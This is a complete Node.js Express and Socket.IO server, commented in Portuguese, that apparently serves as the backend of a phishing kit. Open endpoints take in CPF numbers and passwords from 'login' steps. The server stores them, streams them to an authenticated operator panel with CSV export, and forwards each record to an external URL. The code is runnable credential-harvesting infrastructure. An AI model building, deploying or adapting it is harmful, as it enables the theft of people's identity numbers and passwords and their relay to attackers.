const fs = require('fs');
const fsp = require('fs/promises');
const path = require('path');
const http = require('http');
const express = require('express');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.set('trust proxy', true);
app.disable('x-powered-by');
app.use(express.json({ limit: '32kb' }));
app.use(express.urlencoded({ extended: true, limit: '32kb' }));

const PUBLIC = path.join(__dirname, 'public');
const DATA_DIR = process.env.DATA_DIR || path.join(__dirname, 'data');
const ARQUIVO = path.join(DATA_DIR, 'registros.json');
const MAX = Number(process.env.MAX_REGISTROS) || 500;

/* ---------- credenciais ---------- */
const USER = process.env.PAINEL_USER || 'admin';
const PASS = process.env.PAINEL_PASS || 'troque-esta-senha';
const confere = (u, p) => typeof p === 'string' && typeof u === 'string' && u === USER && p === PASS;

function credenciais(header) {
  const [tipo, cred] = (header || '').split(' ');
  if (tipo !== 'Basic' || !cred) return null;
  const [u, ...resto] = Buffer.from(cred, 'base64').toString('utf8').split(':');
  return { u, p: resto.join(':') };
}

function auth(req, res, next) {
  const c = credenciais(req.headers.authorization);
  if (c && confere(c.u, c.p)) return next();
  res.set('WWW-Authenticate', 'Basic realm="painel"').status(401).json({ ok: false, erro: 'nao autorizado' });
}

/* ---------- persistência ---------- */
let registros = [];

function carregar() {
  try {
    const conteudo = JSON.parse(fs.readFileSync(ARQUIVO, 'utf8'));
    if (Array.isArray(conteudo)) registros = conteudo.slice(0, MAX);
    console.log('carregados', registros.length, 'registros');
  } catch (e) {
    if (e.code !== 'ENOENT') console.warn('falha ao carregar:', e.message);
  }
}

let timerSalvar = null;
let gravando = Promise.resolve();

function salvar() {
  clearTimeout(timerSalvar);
  timerSalvar = setTimeout(function () {
    gravando = gravando.then(async function () {
      try {
        await fsp.mkdir(DATA_DIR, { recursive: true });
        const tmp = ARQUIVO + '.tmp';
        await fsp.writeFile(tmp, JSON.stringify(registros));
        await fsp.rename(tmp, ARQUIVO);
      } catch (e) {
        console.warn('falha ao gravar:', e.message);
      }
    });
  }, 400);
}

/* ---------- throttle simples por IP ---------- */
const janelas = new Map();
const LIMITE = Number(process.env.LIMITE_MINUTO) || 40;

function permitido(ip) {
  const agora = Date.now();
  const atual = janelas.get(ip);
  if (!atual || agora > atual.expira) {
    janelas.set(ip, { n: 1, expira: agora + 60000 });
    return true;
  }
  if (atual.n >= LIMITE) return false;
  atual.n++;
  return true;
}

setInterval(function () {
  const agora = Date.now();
  for (const [ip, j] of janelas) if (agora > j.expira) janelas.delete(ip);
}, 60000).unref();

/* ---------- registro ---------- */
function registrar(pacote, ip) {
  if (registros.some(r => r.horario && r.horario === pacote.horario)) return null;

  const item = {
    id: Math.random().toString(36).slice(2, 10),
    acao: String(pacote.acao || 'login').slice(0, 40),
    etapa: Number(pacote.etapa) || 1,
    cpf: String(pacote.cpf || '').slice(0, 20),
    senha: pacote.senha ? String(pacote.senha).slice(0, 120) : null,
    horario: pacote.horario ? String(pacote.horario).slice(0, 40) : null,
    ip,
    recebidoEm: new Date().toISOString()
  };

  registros.unshift(item);
  if (registros.length > MAX) registros.length = MAX;

  salvar();
  io.emit('novo', item);
  painel.emit('novo', item);
  repassar(item);
  return item;
}

function capturar(pacote, ip) {
  if (!permitido(ip)) return { status: 429, corpo: { ok: false, erro: 'muitas requisicoes' } };
  if (!pacote || !pacote.cpf) return { status: 400, corpo: { ok: false, erro: 'cpf obrigatorio' } };
  const item = registrar(pacote, ip);
  return { status: 200, corpo: { ok: true, duplicado: !item } };
}

/* ---------- repasse ---------- */
const DESTINO = process.env.DESTINO_URL;
const TOKEN = process.env.DESTINO_TOKEN;

async function repassar(item) {
  if (!DESTINO) return;
  try {
    const r = await fetch(DESTINO, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        ...(TOKEN ? { Authorization: 'Bearer ' + TOKEN } : {})
      },
      body: JSON.stringify(item),
      signal: AbortSignal.timeout(8000)
    });
    console.log('repasse', r.status, item.id);
  } catch (e) {
    console.warn('falha no repasse', item.id, e.message);
  }
}

/* ---------- rotas públicas ---------- */
app.post('/dados', (req, res) => {
  const r = capturar(req.body, req.ip);
  res.status(r.status).json(r.corpo);
});

app.get('/dados', (req, res) => {
  const r = capturar(req.query, req.ip);
  res.status(r.status).json(r.corpo);
});

app.get('/saude', (req, res) => {
  res.json({ ok: true, uptime: Math.round(process.uptime()), registros: registros.length });
});

// shell do painel é público; os dados ficam em /api, protegidos
app.get('/painel', (req, res) => {
  res.sendFile(path.join(PUBLIC, 'painel.html'));
});

/* ---------- rotas protegidas ---------- */
app.use('/api', auth);

app.get('/api/sessao', (req, res) => res.json({ ok: true, registros: registros.length }));
app.get('/api/registros', (req, res) => res.json(registros));

app.get('/api/export.csv', (req, res) => {
  const cols = ['horario', 'acao', 'etapa', 'cpf', 'senha', 'ip', 'recebidoEm'];
  const celula = v => '"' + String(v ?? '').replace(/"/g, '""') + '"';
  const linhas = [cols.join(',')]
    .concat(registros.map(r => cols.map(c => celula(r[c])).join(',')))
    .join('\n');

  const nome = 'registros-' + new Date().toISOString().slice(0, 19).replace(/[:T]/g, '-') + '.csv';
  res.set('Content-Type', 'text/csv; charset=utf-8')
     .set('Content-Disposition', 'attachment; filename="' + nome + '"')
     .send('\uFEFF' + linhas);
});

app.post('/api/limpar', (req, res) => {
  registros = [];
  salvar();
  io.emit('limpar');
  painel.emit('limpar');
  res.json({ ok: true });
});

/* ---------- estáticos por último ---------- */
app.use(express.static(PUBLIC, { extensions: ['html'] }));

app.use((req, res) => res.status(404).json({ ok: false, erro: 'rota inexistente' }));

/* ---------- socket público (só recebe) ---------- */
io.on('connection', s => {
  s.on('dados', p => { if (p && p.cpf) registrar(p, s.handshake.address); });
  s.on('mensagem', m => console.log('mensagem', String(m).slice(0, 200)));
});

/* ---------- socket do painel (autenticado) ---------- */
const painel = io.of('/painel');

painel.use((socket, next) => {
  const a = socket.handshake.auth || {};
  if (confere(a.user, a.pass)) return next();

  const c = credenciais(socket.handshake.headers.authorization);
  if (c && confere(c.u, c.p)) return next();

  next(new Error('nao autorizado'));
});

painel.on('connection', s => s.emit('historico', registros));

/* ---------- ciclo de vida ---------- */
function encerrar() {
  clearTimeout(timerSalvar);
  gravando.then(function () {
    server.close(() => process.exit(0));
    setTimeout(() => process.exit(0), 4000).unref();
  });
}

process.on('SIGTERM', encerrar);
process.on('SIGINT', encerrar);

carregar();
server.listen(process.env.PORT || 3000, () => console.log('no ar na porta', process.env.PORT || 3000));
